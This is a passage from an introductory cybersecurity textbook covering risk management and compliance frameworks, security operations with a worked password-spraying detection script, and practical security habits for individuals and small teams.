10. List three attacks on an AI customer-service agent that can issue refunds, and a control for each.

### Key takeaways

- Social engineering exploits human nature; defend with filtering, phishing-resistant MFA, out-of-band verification for payments and resets, and a reporting culture.
- SPF, DKIM and DMARC stop exact domain spoofing but not look-alike domains or compromised accounts.
- Malware ranges from loaders and infostealers to ransomware and wipers; behaviour-based detection and allowlisting beat signatures.
- Ransomware is a human-operated, double-extortion business; immutable backups and early detection are the best answers.
- MFA defeats most password attacks; CDNs and scrubbing services absorb DDoS; TLS with HSTS defeats most interception.
- Vulnerability exploitation, especially of edge devices, is now the top way in; patch by exploitation risk.
- Supply chains, insiders and physical access are attack surfaces too.
- AI makes attacks faster and more convincing but does not change the defences that work; AI systems themselves need protecting.

## Chapter 11: Risk, frameworks and compliance

No organisation can do everything, so security is a series of choices about where to spend limited money and attention. Risk management is how those choices are made deliberately. Frameworks give a structure so nothing important is forgotten, and laws and regulations set minimum requirements that carry penalties. This chapter turns the idea of risk from Chapter 1 into a working method, then surveys the frameworks and laws every security professional meets.

### 11.1 The risk management cycle

Risk management is a continuous cycle with five steps:

1. **Identify** assets, threats and vulnerabilities (Chapter 1’s vocabulary), often through threat modelling (Chapter 2), vulnerability scanning, audits and incident history.
2. **Analyse** each risk’s likelihood and impact.
3. **Evaluate** risks against the organisation’s **risk appetite**: how much risk its leaders are willing to accept in pursuit of their goals. A start-up racing to market and a nuclear power station have very different appetites.
4. **Treat** each risk, choosing one of the four responses from Section 2.8: mitigate, avoid (eliminate), transfer or accept.
5. **Monitor and review**, because threats, systems and the business all change.

The results are recorded in a **risk register**: a list of risks with their scores, owners, treatments and status. A named **risk owner**, usually a business leader rather than the security team, is accountable for each risk, because the decision to accept a risk is a business decision. Security teams advise; leaders decide.

Two terms matter for every risk. **Inherent risk** is the level before any controls; **residual risk** is what remains after them. Controls rarely reduce risk to zero, and the residual risk is what leaders formally accept.

### 11.2 Qualitative and quantitative analysis

Most organisations analyse risk **qualitatively**, scoring likelihood and impact on a simple scale such as 1 to 5 and multiplying them. It is fast and easy to communicate, though the numbers are judgements, not measurements. A small risk register shows the method:

```python
"""A small risk register: score risks, apply controls, and rank what to fix first."""
LEVELS = {1: "Very low", 2: "Low", 3: "Medium", 4: "High", 5: "Very high"}

# (risk, likelihood 1-5, impact 1-5, planned control, likelihood after, impact after)
RISKS = [
    ("Ransomware encrypts file servers",   4, 5, "Immutable backups + EDR",       2, 3),
    ("Email account phished",              5, 4, "Phishing-resistant MFA",        2, 4),
    ("Fake invoice payment (BEC)",         4, 4, "Call-back verification rule",   1, 4),
    ("Laptop stolen",                      3, 3, "Full-disk encryption",          3, 1),
    ("Website down for a day (DDoS)",      2, 3, "CDN with DDoS protection",      1, 2),
    ("Insider copies customer list",       2, 4, "Access review + DLP alerts",    1, 4),
]

def band(score):
    return "HIGH" if score >= 15 else "MEDIUM" if score >= 8 else "LOW"

print(f"{'Risk':34} {'Inherent':>10} {'Residual':>10}  Control")
rows = []
for name, l, i, control, l2, i2 in RISKS:
    inherent, residual = l * i, l2 * i2
    rows.append((inherent - residual, name, inherent, residual, control))
    print(f"{name:34} {inherent:3} {band(inherent):6} {residual:3} {band(residual):6}  {control}")

print("\nControls ranked by risk reduction:")
for reduction, name, inherent, residual, control in sorted(rows, reverse=True):
    print(f"  {reduction:2} points  {control:30} ({name})")

# Quantitative view of one risk: annualised loss expectancy
asset_value = 400_000          # value of the business systems and data at risk, in dollars
exposure_factor = 0.5          # fraction of that value lost in one incident
aro_before, aro_after = 0.3, 0.05   # expected incidents per year
sle = asset_value * exposure_factor
print(f"\nRansomware: SLE ${sle:,.0f}; ALE before ${sle * aro_before:,.0f}, after ${sle * aro_after:,.0f}")
print(f"A control costing under ${sle * (aro_before - aro_after):,.0f} a year pays for itself")
```

Output:

```text
Risk                                 Inherent   Residual  Control
Ransomware encrypts file servers    20 HIGH     6 LOW     Immutable backups + EDR
Email account phished               20 HIGH     8 MEDIUM  Phishing-resistant MFA
Fake invoice payment (BEC)          16 HIGH     4 LOW     Call-back verification rule
Laptop stolen                        9 MEDIUM   3 LOW     Full-disk encryption
Website down for a day (DDoS)        6 LOW      2 LOW     CDN with DDoS protection
Insider copies customer list         8 MEDIUM   4 LOW     Access review + DLP alerts

Controls ranked by risk reduction:
  14 points  Immutable backups + EDR        (Ransomware encrypts file servers)
  12 points  Call-back verification rule    (Fake invoice payment (BEC))
  12 points  Phishing-resistant MFA         (Email account phished)
   6 points  Full-disk encryption           (Laptop stolen)
   4 points  CDN with DDoS protection       (Website down for a day (DDoS))
   4 points  Access review + DLP alerts     (Insider copies customer list)

Ransomware: SLE $200,000; ALE before $60,000, after $10,000
A control costing under $50,000 a year pays for itself
```

Notice how different controls reduce different factors. Encryption on laptops does not make theft less likely, but it slashes the impact, because a stolen encrypted laptop exposes no data. The call-back rule leaves the impact of a successful fraud unchanged but makes success very unlikely. Thinking in terms of likelihood and impact separately helps choose the right control.

**Quantitative** analysis puts money on risk. The classic formulas, shown at the end of the program, are:

- **Single loss expectancy (SLE)** = asset value × **exposure factor** (the fraction lost in one incident).
- **Annualised rate of occurrence (ARO)**: how many times a year the event is expected; 0.3 means roughly once every three years.
- **Annualised loss expectancy (ALE)** = SLE × ARO.

The difference in ALE before and after a control is the most you should pay for it each year. In the example, a ransomware defence that cuts the expected rate from 0.3 to 0.05 a year is worth up to $50,000 a year. Real quantification uses ranges and probability distributions rather than single numbers; the **FAIR** (Factor Analysis of Information Risk) model is the most widely used method. Quantitative analysis is harder, because good data on likelihood is scarce, but it speaks the language of finance and helps leaders compare security with other investments.

### 11.3 Risk treatment in practice

The four treatments apply to every risk:

| Treatment | Example |
| --- | --- |
| Mitigate | Deploy MFA to reduce the likelihood of account takeover |
| Avoid | Stop collecting customers’ dates of birth, which the business does not need |
| Transfer | Use a payment processor so card data never touches your systems; buy cyber insurance |
| Accept | Accept that a public marketing website might be defaced, given its low impact, and record the decision |

**Cyber insurance** deserves a note. It can cover incident response costs, legal fees, business interruption and sometimes extortion payments. Insurers now require evidence of baseline controls, typically MFA, EDR, tested backups and patching, before they will offer cover, which has made insurance a powerful driver of security improvement in smaller organisations. Insurance transfers financial loss, not responsibility: reputational damage and legal duties remain.

### 11.4 Security governance and policy

**Governance** is how an organisation directs and oversees security: who is accountable, how decisions are made, and how leaders know whether security is working. Typical roles are a board that sets risk appetite and asks hard questions, a **chief information security officer (CISO)** who leads the programme, risk owners in the business, and everyone else, who must follow policy.

Governance is written down in a hierarchy of documents:

| Document | Purpose | Example |
| --- | --- | --- |
| Policy | High-level statement of intent and rules, approved by leadership | “All access to company systems requires multi-factor authentication.” |
| Standard | Specific, mandatory requirements that implement a policy | “MFA must use FIDO2 security keys or passkeys for administrators.” |
| Procedure | Step-by-step instructions | How to enrol a new security key |
| Guideline | Recommended, non-mandatory advice | Tips on choosing a passphrase |

Common policies include an acceptable use policy, an information security policy, data classification, access control, incident response, business continuity and supplier security. Policies that nobody reads or follows are worse than useless, because they create false confidence; good ones are short, clear and backed by controls that make compliance the easy path.

**Data classification** underpins much of this: labelling information as, for example, Public, Internal, Confidential or Restricted, with handling rules for each, so that controls match the value of the data.

### 11.5 Security frameworks

A **framework** is a structured set of practices that helps an organisation build and assess a security programme. You do not need to invent one. The main ones:

#### NIST Cybersecurity Framework 2.0

The **NIST Cybersecurity Framework (CSF)**, first published in 2014 for US critical infrastructure and now used worldwide by organisations of every size, was updated to version 2.0 in February 2024. It organises cybersecurity outcomes into six **functions** ([NIST CSWP 29](https://nvlpubs.nist.gov/nistpubs/CSWP/NIST.CSWP.29.pdf)):

| Function | Outcome | Example categories |
| --- | --- | --- |
| Govern (GV) | The organisation’s cybersecurity strategy, expectations and policy are established, communicated and monitored | Organisational context, risk management strategy, roles, policy, oversight, supply chain risk management |
| Identify (ID) | The current cybersecurity risks are understood | Asset management, risk assessment, improvement |
| Protect (PR) | Safeguards to manage risks are used | Identity and access control, awareness and training, data security, platform security, resilience |
| Detect (DE) | Possible attacks and compromises are found and analysed | Continuous monitoring, adverse event analysis |
| Respond (RS) | Action is taken on detected incidents | Incident management, analysis, communication, mitigation |
| Recover (RC) | Affected assets and operations are restored | Recovery plan execution, recovery communication |

Version 2.0 added Govern, recognising that security is a leadership and risk issue, not just a technical one, and gave supply chain risk its own category. The CSF describes outcomes, not specific controls, so organisations use **profiles** to describe their current state and their target, then plan how to close the gap.

#### ISO/IEC 27001

**ISO/IEC 27001** is the leading international standard for an **information security management system (ISMS)**: the policies, processes and controls an organisation uses to manage security risk, run as a continuous improvement cycle. Organisations can be **certified** against it by accredited auditors, which is why customers and partners often ask for it. The 2022 edition’s Annex A lists 93 reference controls grouped into four themes: organisational, people, physical and technological. The companion standard ISO/IEC 27002 explains each control in detail.

#### CIS Critical Security Controls

The **CIS Controls**, from the Center for Internet Security, are a prioritised list of concrete actions. Version 8.1 has 18 controls containing 153 safeguards, divided into three **implementation groups**. **IG1**, called essential cyber hygiene, has 56 safeguards that every organisation should implement, including inventories of hardware and software, secure configuration, account management, data recovery and awareness training. IG2 and IG3 add safeguards for organisations with more resources and higher risk. For a small organisation unsure where to start, IG1 is an excellent answer.

#### Others you will meet

- **NIST SP 800-53**: a large catalogue of security and privacy controls used across the US federal government and beyond, with **SP 800-171** for protecting controlled unclassified information in contractors’ systems.
- **SOC 2**: an audit report, defined by the American Institute of CPAs, on a service organisation’s controls against the trust services criteria (security, availability, processing integrity, confidentiality and privacy). SaaS companies are routinely asked for one.
- **COBIT** for IT governance, and **ITIL** for IT service management, which overlap with security in change and incident management.
- Sector frameworks, such as the **NERC CIP** standards for the North American power grid.

These frameworks overlap heavily, and organisations map them to each other so that one control (for example, MFA) satisfies requirements in several at once.

### 11.6 Laws and regulations

Security is also a legal obligation. The landscape varies by country and sector, and this section is an orientation, not legal advice. The most widely encountered:

| Law or regulation | Scope | Key security requirements |
| --- | --- | --- |
| **GDPR** (EU General Data Protection Regulation, 2018) and **UK GDPR** | Personal data of people in the EU or UK, wherever the organisation is | “Appropriate technical and organisational measures”; data protection by design; notify the regulator of a personal data breach within 72 hours where required; fines up to 20 million euros or 4% of global annual turnover |
| **PCI DSS** (Payment Card Industry Data Security Standard) v4.0.1 | Anyone who stores, processes or transmits payment card data; a contractual industry standard, not a law | 12 requirements covering networks, data protection, vulnerability management, access control, monitoring and policy; all version 4 requirements in force since March 2025 |
| **HIPAA** Security Rule (US) | Health information handled by healthcare providers, insurers and their business associates | Administrative, physical and technical safeguards; breach notification |
| **NIS2 Directive** (EU) | Essential and important entities in sectors such as energy, transport, health, digital infrastructure and manufacturing | Risk management measures, supply chain security, incident reporting (early warning within 24 hours), management accountability |
| **DORA** (EU Digital Operational Resilience Act), applying from January 2025 | Financial entities and their critical technology providers | ICT risk management, incident reporting, resilience testing, third-party risk |
| **Cyber Resilience Act** (EU) | Manufacturers of products with digital elements sold in the EU | Security by design, vulnerability handling, support periods; reporting of actively exploited vulnerabilities since 11 September 2026, main obligations from 11 December 2027 |
| **SEC cybersecurity disclosure rules** (US) | Public companies | Disclose material cybersecurity incidents, generally within four business days of determining materiality; describe risk management and governance annually |
| US state breach notification laws; **CCPA/CPRA** (California) | Personal information of state residents | Notify affected people of breaches; reasonable security; privacy rights |

([European Commission: Cyber Resilience Act](https://digital-strategy.ec.europa.eu/en/policies/cyber-resilience-act)). Two trends run through recent regulation. Responsibility is moving up, to boards and senior managers who can be held personally accountable. And it is moving to suppliers, with software makers expected to ship secure products rather than leave customers to cope. The EU AI Act adds requirements, including cybersecurity and robustness, for high-risk AI systems; the AI safety and governance book in this library covers it.

**Compliance** means meeting these requirements and being able to prove it. It is necessary but not the same as security. An organisation can pass an audit and still be breached, because audits sample controls at a point in time and frameworks set minimums. Good programmes treat compliance as a by-product of managing real risk well, not as the goal.

### 11.7 Business continuity and disaster recovery

Some incidents cannot be prevented, so organisations plan how to keep going. **Business continuity planning (BCP)** keeps critical business functions running during a disruption; **disaster recovery (DR)** restores the IT systems they depend on. Both start with a **business impact analysis** that identifies critical processes and sets two targets for each:

- **Recovery time objective (RTO)**: the maximum acceptable time to restore the process. For a hospital’s patient records, minutes; for an internal wiki, days.
- **Recovery point objective (RPO)**: the maximum acceptable data loss, measured in time. An RPO of one hour means backups or replication at least hourly.

These targets drive the design of backups, redundancy and recovery sites, and they must be tested through exercises. Ransomware has made this planning a core security concern: a plan that assumes the backup servers and the identity system are available fails if the attacker destroyed both.

### 11.8 Worked example: a first-year security plan for a small company

A 60-person marketing agency wins a contract with a bank, which requires evidence of a security programme within a year. It has no security staff. A practical plan using this chapter:

1. **Govern.** The managing director becomes the accountable executive; an operations manager is given part-time responsibility for security with an outside adviser. A one-page information security policy is approved, with acceptable use, access control and incident response policies.
2. **Identify.** Build an inventory of devices, SaaS applications and data. Classify client data as Confidential. Run a risk assessment workshop and create the risk register, similar to Section 11.2, with owners for each risk.
3. **Protect.** Implement CIS Controls IG1, starting with the controls that cut the top risks: SSO with phishing-resistant MFA on all SaaS, managed devices with disk encryption and automatic updates, EDR, a password manager, and a payment verification procedure.
4. **Detect.** Enable and centralise audit logs from the identity provider, email and EDR, with alerts reviewed by a managed detection and response service.
5. **Respond and recover.** Write a short incident response plan with contacts (insurer, legal adviser, the bank’s security team), immutable backups of key systems with a tested restore, and a tabletop exercise (Chapter 12).
6. **Assure.** Map the controls to the bank’s questionnaire and to NIST CSF 2.0; consider ISO 27001 certification in year two. Buy cyber insurance once the insurer’s baseline controls are in place.

The agency ends the year with lower risk, a credible answer for its client, and a programme it can grow. The order matters: govern and identify first, so that the protection budget goes to the risks that matter.

### Exercises

1. Explain the difference between inherent and residual risk, and why a business leader rather than the security team should accept residual risk.
2. Add two risks of your own to `risk_register.py` with controls, and rerun it. Then change the program to print a 5 by 5 matrix showing how many risks fall in each likelihood and impact cell.
3. A laptop fleet worth $300,000 contains customer data. A stolen unencrypted laptop costs an estimated $150,000 in breach costs; about two are stolen each year. Disk encryption reduces the cost of each theft to $2,000. Calculate the ALE before and after, and the maximum worthwhile annual cost of encryption.
4. For each of these, say which risk treatment it is: (a) moving card payments to a hosted payment page; (b) deciding not to launch a feature that would store passport scans; (c) installing EDR; (d) formally recording that an old printer cannot be patched and will be isolated until replacement next year.
5. Name the six NIST CSF 2.0 functions and give one activity for each in a school.
6. Explain why an organisation could be ISO 27001 certified and still suffer a major breach.
7. A European online retailer of 300 staff suffers a breach of customer records. Which laws and standards in Section 11.6 are likely to apply, and what deadlines might it face?
8. Set an RTO and an RPO for (a) a hospital pharmacy system, (b) a company’s payroll system, and (c) a staff intranet, and justify each.

### Key takeaways

- Risk management is a cycle: identify, analyse, evaluate against appetite, treat, monitor. Record it in a risk register with business owners.
- Qualitative scoring is quick; quantitative methods such as ALE and FAIR put risk in financial terms.
- Treat each risk by mitigating, avoiding, transferring or accepting it, and choose controls that cut likelihood or impact where it matters most.
- Governance sets accountability and policy; policies, standards, procedures and guidelines turn intent into action.
- NIST CSF 2.0, ISO 27001 and the CIS Controls are the main frameworks; CIS IG1 is the best starting point for small organisations.
- Laws such as GDPR, NIS2, DORA and the Cyber Resilience Act make security a legal duty with growing personal accountability. Compliance is necessary but not the same as security.
- Business continuity and disaster recovery, with tested RTOs and RPOs, ensure the organisation survives what it cannot prevent.

## Chapter 12: Security operations at a glance

Prevention eventually fails, so every mature security programme also watches for attacks and responds to them. This work is called **security operations**, and it is where many people start their security careers. This chapter is a short tour so that you know how the pieces fit together. The companion book on defensive security and incident response in this library covers every topic here in depth, with hands-on detection engineering, investigations and full incident walkthroughs.

### 12.1 The security operations centre

A **security operations centre (SOC)** is the team, processes and technology that monitor an organisation for threats and respond to them, often around the clock. Large organisations run their own; many smaller ones buy the service from a **managed security service provider (MSSP)** or a **managed detection and response (MDR)** provider. Traditional SOCs are organised in tiers:

| Role | Main work |
| --- | --- |
| Tier 1 analyst | Triage incoming alerts: is this real, is it serious, does it need escalating? |
| Tier 2 analyst or incident responder | Investigate escalated alerts in depth, scope incidents and contain them |
| Tier 3, threat hunter or detection engineer | Hunt for threats that evaded alerts; build and tune detections; reverse-engineer malware |
| SOC manager | Run the team, processes and metrics |

Many modern teams blur the tiers, automate routine triage, and expect analysts to write detections as well as respond to them. AI assistants increasingly summarise alerts, draft investigation queries and propose responses, leaving analysts to verify and decide.

### 12.2 Logs, SIEM and SOAR

Detection starts with data. Useful **log sources** include identity providers and authentication systems, EDR on endpoints, firewalls, proxies and DNS, email security, cloud audit logs (Section 8.5), SaaS audit logs, and application logs. Logs need accurate, synchronised timestamps (Section 3.3), central collection so an attacker cannot erase them from one host, and retention long enough to investigate intrusions discovered months later.

A **security information and event management (SIEM)** platform collects logs from everywhere, normalises them into common fields, stores them for search, and runs **detection rules** that correlate events into alerts. Examples include Splunk, Microsoft Sentinel, Google Security Operations and the open-source Elastic and Wazuh stacks. **Security orchestration, automation and response (SOAR)** tools run **playbooks** that automate repetitive steps, such as enriching an alert with threat intelligence, disabling an account or isolating a host, with an analyst approving risky actions.

### 12.3 Detection engineering

A detection is a rule or model that turns raw events into an alert worth a human’s time. Good detections target behaviours (Section 9.4), are mapped to ATT&CK techniques, are tested against real or simulated attack data, and are tuned to keep false positives low, because analysts drowning in noise miss the real attack, a problem called **alert fatigue**.

Here is a simple behavioural detection for **password spraying** (Section 10.4): one source failing against many different accounts in a short window, especially if it then succeeds. Authentication events, in a common JSON-lines format, are saved as `events.jsonl`:

```text
{"time": "2026-12-22T02:00:01Z", "event": "login_failed", "user": "ana", "src_ip": "198.51.100.23"}
{"time": "2026-12-22T02:00:03Z", "event": "login_failed", "user": "ben", "src_ip": "198.51.100.23"}
{"time": "2026-12-22T02:00:04Z", "event": "login_failed", "user": "carla", "src_ip": "198.51.100.23"}
{"time": "2026-12-22T02:00:06Z", "event": "login_failed", "user": "dev", "src_ip": "198.51.100.23"}
{"time": "2026-12-22T02:00:07Z", "event": "login_failed", "user": "eli", "src_ip": "198.51.100.23"}
{"time": "2026-12-22T02:00:09Z", "event": "login_success", "user": "fay", "src_ip": "198.51.100.23"}
{"time": "2026-12-22T08:15:00Z", "event": "login_failed", "user": "tom", "src_ip": "192.168.10.31"}
{"time": "2026-12-22T08:15:20Z", "event": "login_success", "user": "tom", "src_ip": "192.168.10.31"}
```

```python
"""Detect password spraying: one source failing against many accounts in a short window."""
import json, sys
from collections import defaultdict
from datetime import datetime, timedelta

WINDOW = timedelta(minutes=5)
THRESHOLD = 4                      # distinct accounts failed from one source

events = [json.loads(line) for line in open(sys.argv[1])]
for e in events:
    e["time"] = datetime.fromisoformat(e["time"].replace("Z", "+00:00"))

failures = defaultdict(list)       # src_ip -> [(time, user)]
for e in sorted(events, key=lambda e: e["time"]):
    ip = e["src_ip"]
    if e["event"] == "login_failed":
        failures[ip].append((e["time"], e["user"]))
    recent = [(t, u) for t, u in failures[ip] if e["time"] - t <= WINDOW]
    users = {u for _, u in recent}
    if e["event"] == "login_success" and len(users) >= THRESHOLD:
        print(f"ALERT high: {ip} failed for {len(users)} accounts then logged in as {e['user']} "
              f"at {e['time']:%H:%M:%S} (possible password spray success)")
    elif e["event"] == "login_failed" and len(users) == THRESHOLD:
        print(f"ALERT medium: {ip} failed for {THRESHOLD} different accounts within 5 minutes")
```

```console
$ python3 detect_spray.py events.jsonl
ALERT medium: 198.51.100.23 failed for 4 different accounts within 5 minutes
ALERT high: 198.51.100.23 failed for 5 accounts then logged in as fay at 02:00:09 (possible password spray success)
```

Tom’s single mistyped password in the morning raises nothing; the 2 a.m. spray raises a medium alert, and the success that follows it raises a high one, because `fay`’s account is probably compromised. In a SIEM, the same logic is written in the platform’s query language. Detections can also be written once in **Sigma**, an open, vendor-neutral format for detection rules in YAML that converts to most SIEM languages, which lets teams share detections widely.

### 12.4 Threat intelligence and threat hunting

**Threat intelligence** is information about adversaries, their tools and their targets, used to make better defensive decisions. It ranges from **strategic** (which groups target our sector and why, for leaders) through **operational** (details of a current campaign) to **tactical** (indicators and TTPs for detection). It is shared through industry groups called **ISACs** (information sharing and analysis centres), government agencies such as CISA and the UK’s National Cyber Security Centre, commercial feeds, and standards such as STIX and TAXII for exchanging it automatically. Intelligence is only useful when it leads to action: a new detection, a patch priority, a blocked domain.

**Threat hunting** is the proactive search for attackers who have evaded existing detections. A hunter starts from a hypothesis, often from intelligence or ATT&CK (“a group targeting our sector uses scheduled tasks for persistence; are there unusual scheduled tasks on our servers?”), searches the data, and either finds an intrusion or turns what they learned into a new automated detection.

### 12.5 Incident response

An **incident response (IR)** plan defines how an organisation handles an incident from first sign to final lessons. The classic lifecycle, from NIST Special Publication 800-61, has four phases:

1. **Preparation**: plans, roles, contact lists, tools, logging, training and exercises, all in place before anything happens.
2. **Detection and analysis**: recognising an incident, determining its scope and severity, and documenting evidence.
3. **Containment, eradication and recovery**: stopping the spread (isolating hosts, disabling accounts), removing the attacker’s access and tools, and restoring systems safely, usually from known-good backups.
4. **Post-incident activity**: a blameless review of what happened, what worked and what to improve, feeding back into preparation.

NIST revised SP 800-61 in April 2025 (Revision 3) to align incident response with the six functions of CSF 2.0 (Section 11.5), emphasising that incident response is part of overall risk management rather than a separate discipline. The SANS Institute describes a similar six-step model: preparation, identification, containment, eradication, recovery and lessons learned.

Three practical points matter from day one:

- **Preserve evidence.** Rebooting or wiping a compromised machine destroys the memory and logs investigators need. Isolate it from the network instead, and record what you do.
- **Communicate deliberately.** Incidents involve legal, regulatory, insurance, customer and media communications with deadlines (Section 11.6). Use an out-of-band channel, because attackers may be reading company email.
- **Rehearse.** A **tabletop exercise** walks leaders and responders through a realistic scenario in a meeting room, exposing gaps such as missing contacts, unclear decision rights and untested backups, cheaply and safely.

### 12.6 Testing defences: red, blue and purple teams

Organisations test their defences by attacking them, with permission and clear rules of engagement.

| Activity | What it is |
| --- | --- |
| Vulnerability scanning | Automated tools check systems for known vulnerabilities and misconfigurations |
| Penetration testing | Skilled testers try to exploit weaknesses in a defined scope, such as an application or network, and report what they achieved |
| Red teaming | A longer, goal-based emulation of a real adversary across people, processes and technology, often without most defenders knowing, to test detection and response |
| Blue team | The defenders: SOC, incident responders and the engineers who run controls |
| Purple teaming | Red and blue work together, running attack techniques one at a time and checking whether each is detected, to improve detections quickly |
| Bug bounty and vulnerability disclosure | Outside researchers report vulnerabilities, sometimes for rewards, under published rules |

The ethical hacking books in this library teach the offensive side of these activities. Chapter 14 covers the authorisation and legal framework that separates them from crime.

### 12.7 Measuring security operations

Common metrics include **mean time to detect (MTTD)** and **mean time to respond (MTTR)**, alert volume and the share that are false positives, dwell time in confirmed incidents (Section 9.6), detection coverage mapped to ATT&CK, and patching speed for critical vulnerabilities. Metrics should drive improvement, not become targets that teams game: closing alerts quickly is not the same as handling them well.

### Exercises

1. List six log sources you would collect first for a 500-person company using Microsoft 365, laptops and a cloud-hosted web application, and one attack each would help detect.
2. Explain the difference between a SIEM and a SOAR platform, and give an example playbook.
3. Change `detect_spray.py` so the threshold and window are command-line arguments, and add a rule that alerts when one account fails from more than three different source addresses in ten minutes. What attack does the new rule detect?
4. Why do behavioural detections produce more false positives than indicator matches, and how do detection engineers manage that?
5. Put these incident actions in the order of the NIST lifecycle: restoring a server from backup; writing the lessons-learned report; isolating an infected laptop; buying an EDR product; confirming an alert is a real intrusion.
6. Design a one-hour tabletop exercise for a small company hit by ransomware on a Friday night. List five questions to ask the participants.
7. Explain the difference between penetration testing and red teaming, and when each is appropriate.

### Key takeaways

- Security operations detect and respond to the attacks prevention misses; SOCs can be in-house or bought as MDR.
- Centralised, well-timed, long-retained logs feed SIEM detections and SOAR automation.
- Detection engineering targets behaviours, maps to ATT&CK, and fights alert fatigue through testing and tuning.
- Threat intelligence and hunting find what alerts miss, and turn findings into new detections.
- Incident response follows a prepared lifecycle; preserve evidence, communicate out of band and rehearse with tabletop exercises.
- Red, blue and purple teams test and improve defences; the companion defensive security book and the ethical hacking books go deeper.

## Chapter 13: Security for individuals and small teams

Most people will never run a security operations centre, but everyone has accounts, devices and data worth protecting, and small organisations face the same attackers as large ones with a fraction of the resources. The good news is that a short list of habits stops the great majority of real attacks. This chapter turns the rest of the book into practical action for yourself, your family and a small team.

### 13.1 Start with a personal threat model

Apply the four questions from Chapter 2 to your own life. What are you protecting? For most people the answer is email (the key to every other account), money, photos and documents, phones, and identity. Who might attack? For most people, opportunistic criminals and scammers; for some, a former partner, a stalker, or people hostile to their work, which changes the priorities considerably. What could go wrong, and what will you do about it?

The answers shape the plan. A journalist protecting sources, a person leaving an abusive relationship and a retired teacher need different emphasis, though the foundations below serve everyone.

### 13.2 The essential habits

If you do only these eight things, you will be safer than most people and most small businesses.

| Habit | Why it matters | How |
| --- | --- | --- |
| Use a password manager | Unique, strong passwords everywhere end password reuse, the root of credential stuffing (Section 10.4) | Use a reputable manager; protect it with a long passphrase and MFA |
| Turn on MFA, preferably passkeys | Stolen passwords become useless; passkeys also defeat phishing (Section 5.5) | Start with email, then banking, cloud storage, social media and anything with payment details |
| Secure your email account above all | Email resets every other password | Strongest MFA available, current recovery options, review of connected apps and forwarding rules |
| Keep everything updated | Exploited vulnerabilities are the top way in (Section 1.5) | Automatic updates on phones, computers, browsers and apps; replace devices that no longer receive updates |
| Back up what matters | Ransomware, theft, failure and mistakes all destroy data | Automatic cloud backup with version history, plus an occasional offline copy of irreplaceable files |
| Lock and encrypt devices | A lost phone or laptop should expose nothing | Screen lock with a strong PIN or biometric; full-disk encryption (on by default on modern phones, FileVault on Mac, BitLocker or device encryption on Windows) |
| Pause before acting on urgent requests | Social engineering relies on hurry (Section 10.1) | Verify through a channel you already trust; never use contact details from the message itself |
| Be stingy with what you share | Public details fuel phishing, account recovery attacks and identity fraud | Review social media privacy settings; think before posting travel plans, children’s details or answers to security questions |

### 13.3 Recognising scams

Scams change their stories constantly, but their structure barely changes. Be suspicious of any unexpected contact, by email, text, phone, social media or even in person, that does any of the following:

- creates **urgency or fear**: an account about to close, a parcel held, a fine to pay, a relative in trouble;
- asks you to **pay in unusual ways**: gift cards, cryptocurrency, wire transfers, or moving money to a “safe account”;
- asks for **codes, passwords or remote access**: no legitimate bank, delivery company or technology firm will ask for a one-time code you have just been sent, or ask you to install remote-control software;
- asks you to **keep it secret** from family or colleagues;
- offers something **too good to be true**: investment returns, prizes, jobs that pay for little work, romance that quickly turns to money.

The universal defence is to stop, hang up or close the message, and contact the organisation or person through a channel you find yourself: the number on your bank card, the official app, a phone number you already have. With voice cloning, even a familiar voice is not proof (Section 10.11). Some families agree a code word for genuine emergencies.

If you have been scammed, act quickly: contact your bank immediately (fast reporting improves the chance of recovering money), change passwords and secure your email, report to the police or national fraud reporting service, and warn others. Scammers target people who have already been scammed with fake “recovery” services; be wary of anyone offering to get your money back for a fee.

### 13.4 Phones, home networks and smart devices

**Phones** hold most people’s digital lives. Install apps only from official stores, review app permissions, keep the operating system updated, use a strong screen lock, turn on the find-and-erase feature, and add a PIN to your mobile account with your carrier to resist SIM swapping (Section 5.4). Be cautious with text-message links, which are now clicked more often than email links (Section 1.5).

**Home routers** are small computers that are often forgotten. Change the default administrator password, keep the firmware updated (or replace a router the maker no longer supports), use WPA3 or WPA2 with a long passphrase, turn off remote administration and WPS, and use the guest network for visitors and for smart devices (Section 3.8).

**Smart devices**, such as cameras, doorbells, speakers, televisions and toys, are frequently insecure and rarely updated, as the Mirai botnet showed (Section 10.5). Buy from makers with a track record of security updates (labelling schemes such as the US Cyber Trust Mark and the UK’s product security law help), change default passwords, keep them on a separate network, and switch off features you do not use.

### 13.5 Privacy

Privacy is part of security, because the information you leak is the raw material for attacks. Practical steps: review the privacy settings of your main accounts; limit apps’ access to location, contacts and photos; use browsers with tracking protection; consider a privacy-respecting search engine; remove yourself from data-broker sites where the law allows; and use end-to-end encrypted messaging such as Signal or WhatsApp for sensitive conversations. A reputable consumer VPN can protect you on untrusted networks, but understand its limits (Section 3.7). Use separate email addresses, or the aliases many services offer, to limit what one breach reveals.

### 13.6 When an account is hacked

Signs include password reset emails you did not request, logins from unfamiliar places, messages you did not send, changed recovery details, or friends asking about strange posts. Work through these steps calmly:

1. **Secure your email first**, from a device you trust. Change its password and sign out all other sessions.
2. **Recover the hacked account** through the service’s official recovery process, found by typing its address yourself.
3. **Change the password** to a new unique one, and **turn on MFA** if it was off.
4. **Check recovery details, forwarding rules and connected apps**, which attackers change to keep access.
5. **Check other accounts** that used the same password, and change them.
6. **Scan the device** if malware might be involved, especially an infostealer (Section 10.2); if in doubt, reset the device.
7. **Warn contacts** if the account was used to message them, and tell your bank if financial details may be exposed.
8. **Check whether your details appear in breaches** using a service such as Have I Been Pwned (Section 5.3).

### 13.7 Helping family members

Older relatives and children face particular risks. For older people, scams are the dominant threat: set up automatic updates, a password manager or a simple written system kept somewhere safe, MFA on email and banking, and a standing agreement that they will call you before acting on any unexpected request for money or access. For children, age-appropriate parental controls, conversations about not sharing personal information and about what to do if something online upsets them, and modelling good habits matter more than any single technology. Avoid secretly monitoring adults; it damages trust and can be illegal.

### 13.8 A security baseline for a small team

A small business, charity or club with a handful of staff can reach a strong baseline in a few weeks with modest cost. This list draws on the CIS Controls IG1 (Section 11.5) and government guidance for small organisations, such as the UK’s Cyber Essentials scheme.

| Area | Baseline |
| --- | --- |
| Identity | One account per person in a business email and file-sharing platform; MFA (ideally passkeys) for everyone; separate admin accounts; prompt removal of leavers |
| Devices | Company-managed laptops and phones where possible, with automatic updates, disk encryption, screen locks and built-in or business antivirus/EDR; no shared logins |
| Software | An inventory of the applications in use; remove what is unused; keep everything updated |
| Data | Store business files in the managed cloud platform, not personal accounts or USB sticks; back up critical data with version history and a copy the main admin account cannot delete |
| Email | Platform security features on; SPF, DKIM and DMARC for your domain; a button for staff to report suspicious messages |
